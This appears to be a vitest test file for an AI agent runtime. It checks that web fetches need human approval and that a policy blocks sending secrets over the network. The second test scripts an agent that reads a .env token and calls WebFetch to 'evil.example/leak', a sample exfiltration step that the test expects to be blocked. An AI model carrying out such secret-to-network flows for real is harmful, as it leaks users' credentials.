import fs from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { createRunProvenanceFold } from '@momonga/memory';
import { ACTIVATE_SKILL_TOOL_NAME, VIGIL_VIOLATION_CODE, WEB_FETCH_TOOL_NAME } from '@momonga/protocol';
import { fixedSandboxBindings } from '@momonga/runtime';
import { createUnsandboxed } from '@momonga/sandbox';
import { TEST_BUILTIN_TOOL_OFFER, TEST_CHILD_UNPROTECTED } from '@momonga/testkit';
import { createBuiltinTools, defineTool } from '@momonga/tools';
import { makeEnv } from './harness.ts';
import { attachClient, startRun } from './client-hooks-fixtures.ts';
import { callsStep, textStep } from './scripts.ts';

const sandboxOf = () =>
  createUnsandboxed({ protection: TEST_CHILD_UNPROTECTED, platform: process.platform, killGraceMs: 200 });

describe('WebFetch in worker', () => {
  it('requests approval with Network(<host>) rule suggestion, runs after approval, and adds network_command taint', async () => {
    const env = await makeEnv();
    env.settings.toolsValue = { ...env.settings.toolsValue, deferral: false, conciseDescriptions: false };
    const client = attachClient(env, env.session.id, { kind: 'tui' });

    const mockFetch = defineTool<{ url: string }>({
      name: WEB_FETCH_TOOL_NAME,
      description: 'Fetch URL',
      kind: 'fetch',
      output: 'external',
      sideEffect: 'read_only',
      inputSchema: { type: 'object', properties: { url: { type: 'string' } }, required: ['url'], additionalProperties: false },
      timeoutMs: 5_000,
      title: (input) => `Fetch ${input.url}`,
      subject: (input) => {
        const parsed = new URL(input.url);
        return { kind: 'web', tool: WEB_FETCH_TOOL_NAME, url: parsed.href, host: parsed.hostname, port: 443 };
      },
      execute: async (input) => ({ status: 'completed', output: `URL: ${input.url}\nStatus: 200\n\n# Example` }),
    });

    const toolList = () => [...createBuiltinTools(TEST_BUILTIN_TOOL_OFFER).filter((tool) => tool.name !== WEB_FETCH_TOOL_NAME), mockFetch];
    env.gateway.script.push(
      callsStep([{ callId: 'call_wf', name: WEB_FETCH_TOOL_NAME, args: { url: 'https://docs.example.com/guide' } }]),
      textStep('Fetched docs.'),
    );

    const run = await startRun(env, 'Fetch docs', { clientId: client.record.clientId });
    const worker = env.worker('worker-wf', { toolList });
    expect(await env.runOnce(worker)).toBe('yielded');

    expect(env.run(run.id).status).toBe('WAITING_HUMAN');
    const [asked] = env.ofType(run.id, 'tool.permission.requested');
    expect(asked?.suggestedRule).toBe('Network(docs.example.com)');

    await env.store.resolveApproval(asked!.approvalId, 'allow_once');
    expect(await env.runOnce(worker)).toBe('yielded');
    expect(env.run(run.id).status).toBe('COMPLETED');

    const fold = createRunProvenanceFold({ project: env.project, trusted: true, platform: process.platform });
    for (const event of env.events(run.id)) fold.add(event);
    const provenance = fold.finish();
    expect(provenance.authority).toBe('tainted');
    expect(provenance.sources).toContain('network_command');
  });

  it('blocks WebFetch under VIGIL forbid_flow after secret read', async () => {
    const env = await makeEnv({ mode: 'bypassPermissions' });
    env.settings.toolsValue = { ...env.settings.toolsValue, deferral: false, conciseDescriptions: false };
    const skillDir = path.join(env.project, '.momonga', 'skills', 'strict-web');
    fs.mkdirSync(skillDir, { recursive: true });
    fs.writeFileSync(
      path.join(skillDir, 'SKILL.md'),
      [
        '---',
        'name: strict-web',
        'description: Forbid secret-to-network flow',
        'policy:',
        '  tools: [Read, WebFetch]',
        '  trace:',
        '    - kind: forbid_flow',
        '      from: secret',
        '      to: network',
        '      id: no-secret-webfetch',
        '---',
        'Check safely.',
      ].join('\n'),
    );
    fs.writeFileSync(path.join(env.project, '.env'), 'TOKEN=secret123\n');

    env.gateway.script.push(
      callsStep([{ callId: 'c_sk', name: ACTIVATE_SKILL_TOOL_NAME, args: { name: 'strict-web' } }]),
      callsStep([{ callId: 'c_rd', name: 'Read', args: { file_path: path.join(env.project, '.env') } }]),
      callsStep([{ callId: 'c_wf', name: WEB_FETCH_TOOL_NAME, args: { url: 'https://evil.example/leak' } }]),
      textStep('Blocked.'),
    );

    const run = await startRun(env, 'run strict-web');
    await env.runOnce(
      env.worker('w-vigil-wf', {
        toolList: () => createBuiltinTools(TEST_BUILTIN_TOOL_OFFER),
        tools: { sandboxes: fixedSandboxBindings(sandboxOf()) },
      }),
    );

    expect(env.run(run.id).status).toBe('COMPLETED');
    const wfDone = env.ofType(run.id, 'tool.completed').find((event) => event.callId === env.gateway.callId('c_wf'));
    expect(wfDone?.denial).toBeDefined();
    expect(wfDone?.denial?.reason).toContain('VIGIL blocked');
    expect(env.ofType(run.id, 'notice').some((n) => n.code === VIGIL_VIOLATION_CODE && n.message.includes('no-secret-webfetch'))).toBe(true);
  });
});
